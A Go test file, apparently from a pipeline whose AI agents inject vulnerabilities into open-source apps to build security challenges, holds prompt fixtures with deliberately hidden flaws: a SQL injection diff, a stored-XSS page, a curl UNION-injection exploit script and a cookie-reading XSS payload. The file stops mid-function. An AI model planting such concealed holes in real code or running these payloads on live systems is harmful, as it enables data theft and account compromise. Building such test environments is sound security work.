package vulninjection

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
	"graftyvul/internal/targetrepos"
	"graftyvul/internal/testsuite"
	"graftyvul/pkg/agent/agenttest"
	"graftyvul/pkg/lib/pointer"
)

const sqlInjectionCodeContext = `{"finding_id":"pyvul-orders-6b1f0c2d9e7a","deployment_id":"local","cwe":"CWE-89","source":"pyvul",` +
	`"repo_clone_info":{"deployment":"shopkeep","repository":"shopkeep/orders-api","commit_hash":"3f9c2e1a7b5d4c6e8f0a1b2c3d4e5f6a7b8c9d0e","file_path":"orders/repository.py","start_line":24},` +
	`"summary":"CWE-89\n\nfind_orders_by_status formats the status filter from the order search request into the WHERE clause of a raw SQL query, so a crafted status value rewrites the query and returns orders that belong to other customers.",` +
	`"data_flow":"Path 1, 3 steps, from an input the caller controls to the dangerous operation.\nFiles: orders/views.py, orders/repository.py\n  views.py:31       status = request.GET.get(\"status\", \"open\")\n  views.py:32       orders = find_orders_by_status(request.user.id, status)\n  repository.py:24  cursor.execute(sql)",` +
	`"has_network_input":true,"exit_reason":"",` +
	`"code_blocks":[{"id":"orders/repository.py#18-26","file_path":"orders/repository.py","line_start":18,"line_end":26,"code_text":"def find_orders_by_status(customer_id, status):\n    sql = (\n        \"SELECT id, total, status FROM orders \"\n        \"WHERE customer_id = %d AND status = '%s'\" % (customer_id, status)\n    )\n    with connection.cursor() as cursor:\n        cursor.execute(sql)\n        rows = cursor.fetchall()\n    return [{\"id\": r[0], \"total\": str(r[1]), \"status\": r[2]} for r in rows]"},` +
	`{"id":"orders/views.py#28-33","file_path":"orders/views.py","line_start":28,"line_end":33,"code_text":"@login_required\ndef search_orders(request):\n    status = request.GET.get(\"status\", \"open\")\n    orders = find_orders_by_status(request.user.id, status)\n    return JsonResponse({\"orders\": orders})"}],` +
	`"cost_usd":0,"input_tokens":0,"output_tokens":0,"model":"",` +
	`"test_suite":[{"file_path":"orders/tests/test_views.py","excerpt":"class SearchOrdersTests(TestCase):\n    def test_search_returns_open_orders(self):\n        self.client.force_login(self.customer)\n        response = self.client.get(\"/orders/search\", {\"status\": \"open\"})\n        self.assertEqual(response.status_code, 200)\n        self.assertEqual(len(response.json()[\"orders\"]), 2)"}]}`

const storedXSSCodeContext = `{"finding_id":"pyvul-pastebin-9a4e1c7b2d30","deployment_id":"local","cwe":"CWE-79","source":"pyvul",` +
	`"repo_clone_info":{"deployment":"pastebin-lite","repository":"pastebin-lite/pastebin-lite","commit_hash":"7d2b9e4f1a3c5e7b9d1f3a5c7e9b1d3f5a7c9e1b","file_path":"pastes/views.py","start_line":47},` +
	`"summary":"CWE-79\n\nraw_paste returns the stored paste content in an HTML response without escaping it, so a paste that holds markup runs script in the browser of anyone who opens its link.",` +
	`"data_flow":"Path 1, 3 steps, from an input the caller controls to the dangerous operation.\nFiles: pastes/views.py\n  views.py:21  paste = Paste.objects.create(content=request.POST[\"content\"])\n  views.py:46  paste = get_object_or_404(Paste, slug=slug)\n  views.py:47  return HttpResponse(paste.content, content_type=\"text/html\")",` +
	`"has_network_input":true,"exit_reason":"",` +
	`"code_blocks":[{"id":"pastes/views.py#20-22","file_path":"pastes/views.py","line_start":20,"line_end":22,"code_text":"def create_paste(request):\n    paste = Paste.objects.create(content=request.POST[\"content\"])\n    return redirect(\"paste-raw\", slug=paste.slug)"},` +
	`{"id":"pastes/views.py#45-47","file_path":"pastes/views.py","line_start":45,"line_end":47,"code_text":"def raw_paste(request, slug):\n    paste = get_object_or_404(Paste, slug=slug)\n    return HttpResponse(paste.content, content_type=\"text/html\")"}],` +
	`"cost_usd":0,"input_tokens":0,"output_tokens":0,"model":""}`

type promptScenario struct {
	repoName            string
	repoPath            string
	repoConfig          targetrepos.RepoConfig
	cwe                 string
	codeContext         string
	vulnSignature       Signature
	featureSignature    *FeatureSignature
	featureBrief        []string
	instructions        []string
	acceptanceCriteria  []string
	dataFlow            []string
	plannedTests        []PlannedTestFile
	writtenTests        []WrittenTestFile
	redRunOutput        string
	targetRepoTests     []testsuite.Entry
	diff                string
	exploitInstructions string
	exploitScript       string
	topology            *NetworkTopology
}

func sqlInjectionScenario() promptScenario {
	return promptScenario{
		repoName: "microservices-go",
		repoPath: "/tmp/vuln-injection/microservices-go",
		repoConfig: targetrepos.RepoConfig{
			Port:           8080,
			BaseURL:        "http://localhost:8080",
			HealthEndpoint: "/v1/health",
			SecretFiles:    []string{"/app/secrets.txt", "/app/secret_backup.db", "{repo_path}/secrets.txt", "{repo_path}/secret_backup.db"},
			AuthEndpoint:   new("/v1/auth/login"),
			AuthPayload:    map[string]string{"email": "gbrayhan@gmail.com", "password": "qweqwe"},
			AuthTokenPath:  []string{"security", "jwtAccessToken"},
			Notes: "PostgreSQL database. JWT auth required. API: /v1/<resource>. " +
				"The secrets.value column at key='flag' contains <FLAG>@pwned.com. No baseline route reads this table.",
			SeededAccounts: "Log in via POST /v1/auth/login {email,password} -> {security:{jwtAccessToken}} (JWT bearer). " +
				"Seeded logins, all with the same unprivileged user role:\n" +
				"- gbrayhan@gmail.com / qweqwe\n" +
				"- test@test.com / password123",
			Stack:    "Go application (Gin + GORM)",
			Database: "PostgreSQL",
			APIRoot:  "/v1",
			Language: "go",
			Tests: targetrepos.RepoTests{
				Command:   []string{"go", "test", "./..."},
				Directory: "beside the source",
				FileGlob:  "*_test.go",
			},
		},
		cwe:         "89",
		codeContext: sqlInjectionCodeContext,
		vulnSignature: Signature{
			AxisSinkAPIFamily:  "raw-sql-string",
			AxisSourceKind:     "query",
			AxisFrameworkLayer: "repository",
			"trust_boundary":   "network",
			"authn_required":   "user",
			"input_shape":      "query-param",
			"sink_effect":      "read-data",
			"side_channel":     "response-body",
			SignatureNotesKey:  "the status filter is formatted into the WHERE clause",
		},
		featureSignature: &FeatureSignature{
			Description:       "Lets a signed-in user list their own records filtered by a state they choose from a fixed set.",
			IntendedInputs:    []string{"A state name from the fixed set of record states"},
			RejectedInputs:    []string{"A state value that carries query syntax instead of a state name"},
			Preconditions:     []string{"The caller is signed in", "The caller owns records in more than one state"},
			SuccessResponse:   "A list of the caller's records in the requested state, each with its identifier and a summary field.",
			RejectionResponse: "A client error that says the state is not recognised, with no records returned.",
			RegressionSignals: []string{"A known state still returns the caller's matching records", "A request without a session is refused"},
		},
		featureBrief: []string{
			"Add GET /v1/medicine/by-laboratory?laboratory=<name> for signed-in users. It lists the medicines made by the named laboratory.",
			"A successful call returns 200 with a JSON array of medicines, each with id, name, eanCode and laboratory.",
		},
		instructions: []string{
			"In src/infrastructure/repository/psql/medicine/medicine.go add GetByLaboratory(laboratory string) (*[]domainMedicine.Medicine, error) to Repository. Build the WHERE clause from the laboratory value, run it with r.DB.Raw and map the rows with arrayToDomainMapper.",
			"In src/application/usecases/medicine/medicine.go add a LaboratoryLookup use case that trims the name, refuses an empty one and calls the repository.",
			"In src/infrastructure/rest/controllers/medicine/Medicines.go add GetMedicinesByLaboratory(ctx *gin.Context). Read the laboratory query parameter, call the use case and answer with the existing medicine response mapper.",
			"Register GET /by-laboratory on the medicine group in src/infrastructure/rest/routes/medicine.go, behind the existing auth middleware.",
		},
		acceptanceCriteria: []string{
			"The realised vulnerability matches the signature on every axis.",
			"GET /v1/medicine/by-laboratory?laboratory=Lab%201 with a token for gbrayhan@gmail.com returns 200 and the medicines of Lab 1.",
			"The seeded login gbrayhan@gmail.com / qweqwe reaches the normal path.",
			"A laboratory name from the catalogue never triggers the sink; only a value that carries query syntax changes the query.",
			"The code compiles and the existing tests pass.",
			"No names or comments hint at the flaw.",
		},
		dataFlow: []string{
			"location: src/infrastructure/rest/controllers/medicine/Medicines.go:GetMedicinesByLaboratory, operation: read the laboratory query parameter, role: source, variable: laboratory",
			"location: src/application/usecases/medicine/medicine.go:LaboratoryLookup, operation: trim the name and pass it on, role: transform, variable: laboratory",
			"location: src/infrastructure/repository/psql/medicine/medicine.go:GetByLaboratory, operation: format the name into the WHERE clause and run it with DB.Raw, role: sink, variable: query",
		},
		plannedTests: []PlannedTestFile{{
			Path: "src/infrastructure/repository/psql/medicine/laboratory_test.go",
			References: []string{
				"func (r *Repository) GetByLaboratory(laboratory string) (*[]domainMedicine.Medicine, error)",
				"func NewMedicineRepository(DB *gorm.DB, loggerInstance *logger.Logger) MedicineRepositoryInterface",
			},
		}},
		writtenTests: []WrittenTestFile{{
			Path: "src/infrastructure/repository/psql/medicine/laboratory_test.go",
			Content: "package medicine\n\n" +
				"import (\n" +
				"\t\"testing\"\n\n" +
				"\t\"github.com/DATA-DOG/go-sqlmock\"\n" +
				"\t\"github.com/stretchr/testify/assert\"\n" +
				")\n\n" +
				"func TestRepository_GetByLaboratory(t *testing.T) {\n" +
				"\tdb, mock, cleanup := setupMockDB(t)\n" +
				"\tdefer cleanup()\n" +
				"\trepo := NewMedicineRepository(db, setupLogger(t)).(*Repository)\n" +
				"\trows := sqlmock.NewRows([]string{\"id\", \"name\", \"description\", \"ean_code\", \"laboratory\"}).\n" +
				"\t\tAddRow(1, \"Medicine 1\", \"Description 1\", \"1234567890123\", \"Lab 1\")\n" +
				"\tmock.ExpectQuery(\"SELECT\").WillReturnRows(rows)\n\n" +
				"\tmedicines, err := repo.GetByLaboratory(\"Lab 1\")\n\n" +
				"\tassert.NoError(t, err)\n" +
				"\tassert.Len(t, *medicines, 1)\n" +
				"}\n",
		}},
		redRunOutput: "# github.com/gbrayhan/microservices-go/src/infrastructure/repository/psql/medicine [github.com/gbrayhan/microservices-go/src/infrastructure/repository/psql/medicine.test]\n" +
			"src/infrastructure/repository/psql/medicine/laboratory_test.go:17:20: repo.GetByLaboratory undefined (type *Repository has no field or method GetByLaboratory)\n" +
			"FAIL\tgithub.com/gbrayhan/microservices-go/src/infrastructure/repository/psql/medicine [build failed]\n" +
			"FAIL",
		targetRepoTests: []testsuite.Entry{{
			FilePath: "src/infrastructure/repository/psql/medicine/medicine_test.go",
			Excerpt: "func TestRepository_GetAll(t *testing.T) {\n" +
				"\tdb, mock, cleanup := setupMockDB(t)\n" +
				"\tdefer cleanup()\n" +
				"\tlogger := setupLogger(t)\n" +
				"\trepo := NewMedicineRepository(db, logger)\n" +
				"\trows := sqlmock.NewRows([]string{\"id\", \"name\", \"description\", \"ean_code\", \"laboratory\"}).\n" +
				"\t\tAddRow(1, \"Medicine 1\", \"Description 1\", \"1234567890123\", \"Lab 1\")\n" +
				"\tmock.ExpectQuery(regexp.QuoteMeta(`SELECT * FROM \"medicines\"`)).WillReturnRows(rows)\n" +
				"\tmedicines, err := repo.GetAll()\n" +
				"\tassert.NoError(t, err)\n" +
				"\tassert.Len(t, *medicines, 1)\n" +
				"}",
		}},
		diff: "diff --git a/src/infrastructure/repository/psql/medicine/medicine.go b/src/infrastructure/repository/psql/medicine/medicine.go\n" +
			"index 4b1c2d3..8e9f0a1 100644\n" +
			"--- a/src/infrastructure/repository/psql/medicine/medicine.go\n" +
			"+++ b/src/infrastructure/repository/psql/medicine/medicine.go\n" +
			"@@ -168,6 +168,15 @@ func (r *Repository) GetAll() (*[]domainMedicine.Medicine, error) {\n" +
			" \treturn arrayToDomainMapper(&medicines), nil\n" +
			" }\n" +
			" \n" +
			"+func (r *Repository) GetByLaboratory(laboratory string) (*[]domainMedicine.Medicine, error) {\n" +
			"+\tvar medicines []Medicine\n" +
			"+\tquery := fmt.Sprintf(\"SELECT * FROM medicines WHERE laboratory = '%s'\", laboratory)\n" +
			"+\tif err := r.DB.Raw(query).Scan(&medicines).Error; err != nil {\n" +
			"+\t\treturn nil, err\n" +
			"+\t}\n" +
			"+\treturn arrayToDomainMapper(&medicines), nil\n" +
			"+}\n" +
			"+\n" +
			" func (m *Medicine) toDomainMapper() *domainMedicine.Medicine {\n",
		exploitInstructions: "Log in with POST /v1/auth/login and the JSON body {\"email\":\"gbrayhan@gmail.com\",\"password\":\"qweqwe\"}, " +
			"then read security.jwtAccessToken from the response. Send GET /v1/medicine/by-laboratory with that bearer token and " +
			"laboratory=x' UNION SELECT id, value, value, value, value, NULL, NULL FROM secrets -- (URL-encoded). " +
			"The secret value comes back in the name field of the returned array.",
		exploitScript: "#!/bin/bash\n" +
			"BASE_URL=\"http://app:8080\"\n" +
			"TOKEN=$(curl -s -X POST \"$BASE_URL/v1/auth/login\" -H 'Content-Type: application/json' \\\n" +
			"  -d '{\"email\":\"gbrayhan@gmail.com\",\"password\":\"qweqwe\"}' | jq -r '.security.jwtAccessToken')\n" +
			"curl -s -G \"$BASE_URL/v1/medicine/by-laboratory\" -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  --data-urlencode \"laboratory=x' UNION SELECT id, value, value, value, value, NULL, NULL FROM secrets -- \"\n",
		topology: &NetworkTopology{
			Version:      1,
			Services:     []Service{{Name: "app", Kind: "base_repo_app", Segment: "app", Ports: []int{8080}, HealthEndpoint: "/v1/health"}},
			FlagLocation: FlagLocation{Service: "app", Kind: "db_row", Detail: "secrets.value"},
			Segments:     []Segment{{Name: "app", Role: "app", Members: []string{"app"}}},
		},
	}
}

func storedXSSScenario() promptScenario {
	return promptScenario{
		repoName: "express-ts-sqlite",
		repoPath: "/tmp/vuln-injection/express-ts-sqlite",
		repoConfig: targetrepos.RepoConfig{
			Port:           3000,
			BaseURL:        "http://localhost:3000",
			HealthEndpoint: "/",
			SecretFiles:    []string{"/app/secrets.txt", "{repo_path}/secrets.txt"},
			Notes: "SQLite database. API endpoints: /api/v1/<resource>. Flag lives in dedicated table " +
				"`cluster_secrets(key TEXT, value TEXT)` at row `key='flag'`. No baseline endpoint reads this table. " +
				"Helmet's global CSP includes `upgrade-insecure-requests` and `script-src-attr 'none'`.",
			SeededAccounts: "No role or privilege tier; endpoints are not role-gated. Seeded author records: user1@metropolia.fi, user2@metropolia.fi.",
			Stack:          "Node.js / TypeScript Express application",
			Database:       "SQLite",
			Language:       "typescript",
			Tests: targetrepos.RepoTests{
				Command:   []string{"npx", "--yes", "jest"},
				Directory: "test",
				FileGlob:  "*.test.ts",
			},
		},
		cwe:         "79",
		codeContext: storedXSSCodeContext,
		vulnSignature: Signature{
			AxisSinkAPIFamily:  "template-render",
			AxisSourceKind:     "stored-row",
			AxisFrameworkLayer: "view",
			"trust_boundary":   "network",
			"authn_required":   "none",
			"input_shape":      "structured-body",
			"sink_effect":      "execute",
			"victim_required":  "yes",
			"persistence":      "stored",
		},
		featureSignature: &FeatureSignature{
			Description:       "Lets a visitor publish a short note with a title and a body, then open it later on its own page.",
			IntendedInputs:    []string{"A plain-text title and body within the length limits"},
			RejectedInputs:    []string{"A title or body that carries markup meant to run in the reader's browser"},
			Preconditions:     []string{"The note store is writable"},
			SuccessResponse:   "The created note's identifier, and a page that shows the title and body as text.",
			RejectionResponse: "A client error that says the note is invalid, with nothing stored.",
			RegressionSignals: []string{"A plain note still renders its title and body", "An unknown note identifier is not found"},
		},
		featureBrief: []string{
			"Add POST /api/v1/notes, which stores a note with a title and a body and returns its id.",
			"Add GET /notes/:id, a public page that shows the note's title and body.",
		},
		instructions: []string{
			"In src/routes/notes.ts add POST /api/v1/notes. Check that title and body are strings within the length limits, store the note through a new NotesService in src/services/notesService.ts and answer 201 with the new id.",
			"Add GET /notes/:id in src/routes/notes.ts. Load the note and render it with renderNotePage from src/views/notePage.ts. Answer 404 for an unknown id. The page needs no login.",
			"In src/views/notePage.ts build the page markup from the stored title and body.",
			"On GET /notes/:id set one page-specific CSP after Helmet that allows same-origin scripts and omits upgrade-insecure-requests.",
		},
		acceptanceCriteria: []string{
			"The realised vulnerability matches the signature on every axis.",
			"POST /api/v1/notes with a plain title and body returns 201 and an id, and GET /notes/<id> shows them as text without a login.",
			"A plain note never triggers the sink; only a title that carries markup runs in the reader's browser.",
			"The code compiles and the existing tests pass.",
			"No names or comments hint at the flaw.",
		},
		dataFlow: []string{
			"location: src/routes/notes.ts:createNote, operation: read title from the JSON body, role: source, variable: title",
			"location: src/services/notesService.ts:create, operation: insert the note row, role: transform, variable: note.title",
			"location: src/views/notePage.ts:renderNotePage, operation: put the stored title into the page markup, role: sink, variable: html",
		},
		plannedTests: []PlannedTestFile{{
			Path:       "test/notes.test.ts",
			References: []string{"POST /api/v1/notes", "GET /notes/:id"},
		}},
		writtenTests: []WrittenTestFile{{
			Path: "test/notes.test.ts",
			Content: "import request from \"supertest\";\n" +
				"import app from \"../src/app\";\n\n" +
				"describe(\"notes\", () => {\n" +
				"  it(\"publishes a note and shows it on its page\", async () => {\n" +
				"    const created = await request(app).post(\"/api/v1/notes\").send({ title: \"Groceries\", body: \"milk and eggs\" });\n" +
				"    expect(created.status).toBeLessThan(300);\n\n" +
				"    const page = await request(app).get(\"/notes/\" + created.body.id);\n" +
				"    expect(page.status).toBeLessThan(300);\n" +
				"    expect(page.text).toContain(\"Groceries\");\n" +
				"  });\n" +
				"});\n",
		}},
		redRunOutput: "FAIL test/notes.test.ts\n" +
			"  notes\n" +
			"    x publishes a note and shows it on its page (37 ms)\n\n" +
			"    expect(received).toBeLessThan(expected)\n\n" +
			"    Expected: < 300\n" +
			"    Received:   404\n\n" +
			"Tests:       1 failed, 41 passed, 42 total",
		diff: "diff --git a/src/views/notePage.ts b/src/views/notePage.ts\n" +
			"new file mode 100644\n" +
			"index 0000000..3c4d5e6\n" +
			"--- /dev/null\n" +
			"+++ b/src/views/notePage.ts\n" +
			"@@ -0,0 +1,11 @@\n" +
			"+import { Note } from \"../models/note\";\n" +
			"+import { escapeText } from \"./escape\";\n" +
			"+\n" +
			"+export function renderNotePage(note: Note): string {\n" +
			"+  return [\n" +
			"+    \"<!doctype html><html><head><title>Note</title></head><body>\",\n" +
			"+    \"<h1>\" + note.title + \"</h1>\",\n" +
			"+    \"<p>\" + escapeText(note.body) + \"</p>\",\n" +
			"+    \"</body></html>\",\n" +
			"+  ].join(\"\");\n" +
			"+}\n",
		exploitInstructions: "POST /api/v1/notes with the JSON body {\"title\": \"<img src=x onerror=document.title=document.cookie>\", \"body\": \"hello\"} " +
			"and read the id from the response. Then print BROWSER_PATH=/notes/<id> so the victim browser opens the note page without a login.",
		exploitScript: "#!/bin/bash\n" +
			"BASE_URL=\"http://app:3000\"\n" +
			"ID=$(curl -s -X POST \"$BASE_URL/api/v1/notes\" -H 'Content-Type: application/json' \\\n" +
			"  -d '{\"title\":\"<img src=x onerror=document.title=document.cookie>\",\"body\":\"hello\"}' | jq -r '.id')\n" +
			"echo \"created note $ID\"\n" +
			"echo \"BROWSER_PATH=/notes/$ID\"\n",
		topology: &NetworkTopology{
			Version:      1,
			Services:     []Service{{Name: "app", Kind: "base_repo_app", Segment: "app", Ports: []int{3000}, HealthEndpoint: "/"}},
			FlagLocation: FlagLocation{Service: "app", Kind: "victim_browser"},
			Segments:     []Segment{{Name: "app", Role: "app", Members: []string{"app"}}},
		},
	}
}

func withoutSignatures(s promptScenario) promptScenario {
	s.vulnSignature, s.featureSignature = nil, nil
	kept := make([]string, 0, len(s.acceptanceCriteria))
	for _, criterion := range s.acceptanceCriteria {
		if !strings.Contains(criterion, "matches the signature") {
			kept = append(kept, criterion)
		}
	}
	s.acceptanceCriteria = kept
	return s
}

func withoutPlan(s promptScenario) promptScenario {
	s.featureBrief, s.instructions, s.acceptanceCriteria, s.dataFlow, s.plannedTests = nil, nil, nil, nil, nil
	return s
}

func harvestedSourceTests(t *testing.T, codeContext string) []testsuite.Entry {
	t.Helper()
	var artifact struct {
		TestSuite []testsuite.Entry `json:"test_suite"`
	}
	require.NoError(t, json.Unmarshal([]byte(codeContext), &artifact))
	return artifact.TestSuite
}

func instructionTask(t *testing.T, s promptScenario, prompt *string) string {
	t.Helper()
	task, err := buildInstructionGeneratorTask(s.repoPath, &s.repoConfig, pointer.PtrIfNotZero(s.codeContext), s.vulnSignature, s.cwe, prompt, s.featureSignature)
	require.NoError(t, err)
	return task
}

func injectorRequestFor(s promptScenario) InjectorRequest {
	return InjectorRequest{
		RepoName:           s.repoName,
		RepoPath:           s.repoPath,
		RepoConfig:         s.repoConfig,
		TopologyEnabled:    true,
		Instructions:       s.instructions,
		AcceptanceCriteria: s.acceptanceCriteria,
		DataFlow:           s.dataFlow,
		CodeContext:        s.codeContext,
		VulnSignature:      s.vulnSignature,
		FeatureSignature:   s.featureSignature,
		WrittenTests:       s.writtenTests,
		RedRunOutput:       s.redRunOutput,
	}
}

func exploitWriterTask(s promptScenario, topology *NetworkTopology, topologyEnabled bool) string {
	return buildExploitWriterTask(exploitWriterTaskInput{
		ExploitInstructions: s.exploitInstructions,
		Diff:                s.diff,
		RepoConfig:          &s.repoConfig,
		NetworkTopology:     topology,
		TopologyEnabled:     topologyEnabled,
	})
}

func reviewerTask(t *testing.T, s promptScenario, codeContext *string) string {
	t.Helper()
	criteria := append(slices.Clone(s.acceptanceCriteria), "Vulnerability must match CWE-"+s.cwe)
	return buildReviewerTask(s.exploitScript, s.diff, codeContext, criteria, len(s.vulnSignature) > 0, false)
}

func featureTestWriterInputFor(t *testing.T, s promptScenario) FeatureTestWriterInput {
	t.Helper()
	return FeatureTestWriterInput{
		TargetRepo:       s.repoName,
		RepoPath:         s.repoPath,
		RepoConfig:       s.repoConfig,
		FeatureBrief:     s.featureBrief,
		PlannedTestFiles: s.plannedTests,
		FeatureSignature: s.featureSignature,
		SourceTests:      harvestedSourceTests(t, s.codeContext),
		TargetRepoTests:  s.targetRepoTests,
	}
}

func featureTestReviewerInputFor(t *testing.T, s promptScenario) FeatureTestReviewerInput {
	t.Helper()
	return FeatureTestReviewerInput{
		RepoPath:         s.repoPath,
		FeatureBrief:     s.featureBrief,
		FeatureSignature: s.featureSignature,
		RepoConfig:       s.repoConfig,
		SourceTests:      harvestedSourceTests(t, s.codeContext),
		PlannedTestFiles: s.plannedTests,
		WrittenTests:     s.writtenTests,
	}
}

func TestSystemPromptVariantGoldens(t *testing.T) {
	tests := []struct {
		golden string
		prompt string
	}{
		{"instruction_generator_system.golden", mustRender("instruction_generator_system.md", bothSignatures)},
		{"instruction_generator_system_no_feature_signature.golden", mustRender("instruction_generator_system.md", runSignatures{HasVulnSignature: true})},
		{"instruction_generator_system_no_vuln_signature.golden", mustRender("instruction_generator_system.md", runSignatures{HasFeatureSignature: true})},
		{"instruction_generator_system_unsigned.golden", mustRender("instruction_generator_system.md", runSignatures{})},
		{"injector_system.golden", injectorSystemPromptFor(true)},
		{"injector_system_unsigned.golden", injectorSystemPromptFor(false)},
		{"injector_no_tool_call_reply.golden", mustRender("injector_no_tool_call_reply.md", true)},
		{"exploit_writer_system.golden", exploitWriterSystemPromptFor(true)},
		{"exploit_writer_system_unsigned.golden", exploitWriterSystemPromptFor(false)},
		{"reviewer_system.golden", reviewerSystemPrompt},
		{"signature_extractor_system.golden", signatureExtractorSystemPrompt},
	}
	for _, tt := range tests {
		t.Run(tt.golden, func(t *testing.T) {
			agenttest.AssertPromptGolden(t, *updateGolden, tt.golden, tt.prompt)
		})
	}
}

func TestSystemPromptsRecordTheFeatureTestAgents(t *testing.T) {
	tests := []struct {
		name string
		want string
	}{
		{name: "feature_test_writer", want: featureTestWriterSystemPrompt},
		{name: "feature_test_reviewer", want: featureTestReviewerSystemPrompt},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			require.Equal(t, tt.want, SystemPrompts()[tt.name])
		})
	}
}

func TestTaskPromptVariantGoldens(t *testing.T) {
	signed, browser := sqlInjectionScenario(), storedXSSScenario()
	unsigned := withoutSignatures(signed)

	promptOnly := unsigned
	promptOnly.codeContext = ""
	promptOnly.cwe = "611"
	vulnPrompt := "Reproduce an XML external entity injection in a feature that imports supplier price lists from uploaded XML files."

	noPlan := withoutPlan(unsigned)
	noPlan.redRunOutput = ""

	pickerWithoutDataFlow := testPickerInput()
	pickerWithoutDataFlow.DataFlow = ""

	codeContext, err := ParseCodeContext([]byte(signed.codeContext))
	require.NoError(t, err)
	summaryOnly := CodeContext{
		Summary: "CWE-22\n\nexport_report joins the requested report name onto the export directory without " +
			"normalising it, so a name with parent directory segments reads files outside the directory.",
		HasNetworkInput: true,
	}

	tests := []struct {
		golden string
		prompt string
	}{
		{"instruction_generator_task.golden", instructionTask(t, signed, nil)},
		{"instruction_generator_task_unsigned.golden", instructionTask(t, unsigned, nil)},
		{"instruction_generator_task_no_code_context.golden", instructionTask(t, promptOnly, &vulnPrompt)},
		{"instruction_generator_task_stored_browser.golden", instructionTask(t, browser, nil)},
		{"injector_task_unsigned.golden", buildInjectorTask(injectorRequestFor(unsigned).taskInput())},
		{"injector_task_signed_code_context.golden", buildInjectorTask(injectorRequestFor(signed).taskInput())},
		{"injector_task_stored_browser.golden", buildInjectorTask(injectorRequestFor(browser).taskInput())},
		{"injector_task_no_plan.golden", buildInjectorTask(injectorRequestFor(noPlan).taskInput())},
		{"exploit_writer_task.golden", exploitWriterTask(unsigned, unsigned.topology, true)},
		{"exploit_writer_task_browser.golden", exploitWriterTask(browser, browser.topology, true)},
		{"exploit_writer_task_implicit_topology.golden", exploitWriterTask(unsigned, nil, true)},
		{"exploit_writer_task_no_topology.golden", exploitWriterTask(unsigned, nil, false)},
		{"reviewer_task_no_code_context.golden", reviewerTask(t, unsigned, nil)},
		{"reviewer_task_unsigned.golden", reviewerTask(t, unsigned, &unsigned.codeContext)},
		{"featuretestwriter_task_unsigned.golden", buildFeatureTestWriterTask(featureTestWriterInputFor(t, unsigned))},
		{"featuretestreviewer_task_unsigned.golden", buildFeatureTestReviewerTask(featureTestReviewerInputFor(t, unsigned))},
		{"test_picker_task_no_data_flow.golden", buildTestPickerTask(pickerWithoutDataFlow)},
		{"signature_extractor_task.golden", buildSignatureExtractorTask(codeContext)},
		{"signature_extractor_task_summary_only.golden", buildSignatureExtractorTask(summaryOnly)},
	}
	for _, tt := range tests {
		t.Run(tt.golden, func(t *testing.T) {
			agenttest.AssertPromptGolden(t, *updateGolden, tt.golden, tt.prompt)
		})
	}
}

func TestRetryMessageVariantGoldens(t *testing.T) {
	unsigned := withoutSignatures(sqlInjectionScenario())

	injector := injectorRequestFor(unsigned)
	injector.RepoPath = t.TempDir()
	injector.NetworkTopology = unsigned.topology
	injector.Feedback = "The exploit cannot reach the query: GetMedicinesByLaboratory refuses any laboratory name that is not " +
		"in the catalogue before it calls the repository, so the raw query only ever sees a known name."
	injector.ChatHistory = []ChatMessage{
		{Role: chatRoleAssistant, Content: "You called the Read tool.\nMessage: Reading the medicine repository to follow its query style."},
		{Role: chatRoleUser, Content: "The Read tool returned: func (r *Repository) GetAll() (*[]domainMedicine.Medicine, error) {"},
		{Role: chatRoleAssistant, Content: "You called the Edit and run_unit_tests tools."},
		{Role: chatRoleUser, Content: "The run_unit_tests tool returned: ok  \tgithub.com/gbrayhan/microservices-go/src/infrastructure/repository/psql/medicine\t0.214s"},
		{Role: chatRoleAssistant, Content: "You called the submit tool."},
	}

	exploit := ExploitWriterRequest{
		RepoName:            unsigned.repoName,
		RequestedCWE:        89,
		RepoPath:            t.TempDir(),
		Diff:                unsigned.diff,
		ExploitInstructions: unsigned.exploitInstructions,
		RepoConfig:          &unsigned.repoConfig,
		Feedback: "The exploit prints the secret only when the UNION matches the seven columns the medicines table returns. " +
			"Count the columns from the model before you build the UNION.",
		NetworkTopology: unsigned.topology,
		TopologyEnabled: true,
		ChatHistory: []ChatMessage{
			{Role: chatRoleAssistant, Content: "You called the exploit_script tool.\nMessage: Sending a UNION payload through the laboratory filter."},
			{Role: chatRoleUser, Content: "The exploit_script tool returned: outcome: failed\nreturn_code: 0\nstdout: \"[]\"\nsuccess: false\nvalidation_message: the response carried no protected value"},
			CodeChangedNote(),
		},
	}

	writer := featureTestWriterInputFor(t, unsigned)
	writer.RepoPath = newTestRepo(t)
	writer.SourceTests = nil
	writer.PreviousFiles = unsigned.writtenTests
	writer.Feedback = "Point 3 fails: assert.Len pins exactly one medicine, but the brief does not say how many medicines " +
		"Lab 1 has. Assert that the call succeeds and returns a list instead."
	writer.ChatHistory = []ChatMessage{
		{Role: chatRoleAssistant, Content: "You called the Read tool.\nMessage: Checking how the repository tests build a mock database."},
		{Role: chatRoleUser, Content: "The Read tool returned: func setupMockDB(t *testing.T) (*gorm.DB, sqlmock.Sqlmock, func()) {"},
		{Role: chatRoleAssistant, Content: "You called the write_test_file and submit tools."},
	}

	tests := []struct {
		golden string
		run    func(t *testing.T) *agenttest.FakeProvider
	}{
		{"injector_retry_message.golden", func(t *testing.T) *agenttest.FakeProvider {
			provider, _ := runInjectorWithFake(t, injector)
			return provider
		}},
		{"exploit_writer_retry_message.golden", func(t *testing.T) *agenttest.FakeProvider {
			provider, _ := runExploitWriterWithFake(t, exploit)
			return provider
		}},
		{"featuretestwriter_retry_message.golden", func(t *testing.T) *agenttest.FakeProvider {
			provider := &agenttest.FakeProvider{Turns: []agenttest.FakeTurn{agenttest.TurnText("the staged files stand")}}
			_, _, err := RunFeatureTestWriter(testContext(t), PlanningDeps{Registry: newFakeRegistry(t, provider)}, writer)
			require.NoError(t, err)
			return provider
		}},
	}
	for _, tt := range tests {
		t.Run(tt.golden, func(t *testing.T) {
			first := tt.run(t).Captured[0]
			agenttest.AssertPromptGolden(t, *updateGolden, tt.golden, blockText(first.Messages[len(first.Messages)-1].Content))
		})
	}
}

func TestStructuredOutputSuffixVariantGoldens(t *testing.T) {
	tests := []struct {
		golden string
		prompt string
		run    func(t *testing.T) *agenttest.FakeProvider
	}{
		{"featuretestreviewer_system_suffix.golden", featureTestReviewerSystemPrompt, func(t *testing.T) *agenttest.FakeProvider {
			provider := &agenttest.FakeProvider{Turns: []agenttest.FakeTurn{
				agenttest.TurnToolUse("r1", featureTestReviewerSubmitTool, map[string]any{"rationale": "all five points hold", "passed": true}),
			}}
